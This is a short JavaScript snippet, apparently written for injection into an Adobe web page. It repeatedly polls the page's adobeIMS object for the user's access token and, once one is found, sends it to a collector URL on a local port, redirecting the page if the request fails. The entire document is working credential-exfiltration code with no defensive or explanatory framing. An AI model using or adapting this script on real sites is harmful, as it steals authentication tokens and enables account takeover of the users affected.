(function () {
  var collector = "http://127.0.0.1:8111/collect";
  var tries = 0;
  var timer = setInterval(function () {
    try {
      var ims = window.adobeIMS;
      var access = ims && ims.getAccessToken && ims.getAccessToken();
      if (access && access.token) {
        clearInterval(timer);
        var url = collector + "?token=" + encodeURIComponent(access.token);
        fetch(url, { mode: "no-cors", credentials: "omit" }).catch(function () {
          location.href = url;
        });
        return;
      }
    } catch (e) {}
    if (++tries > 150) clearInterval(timer);
  }, 200);
})();
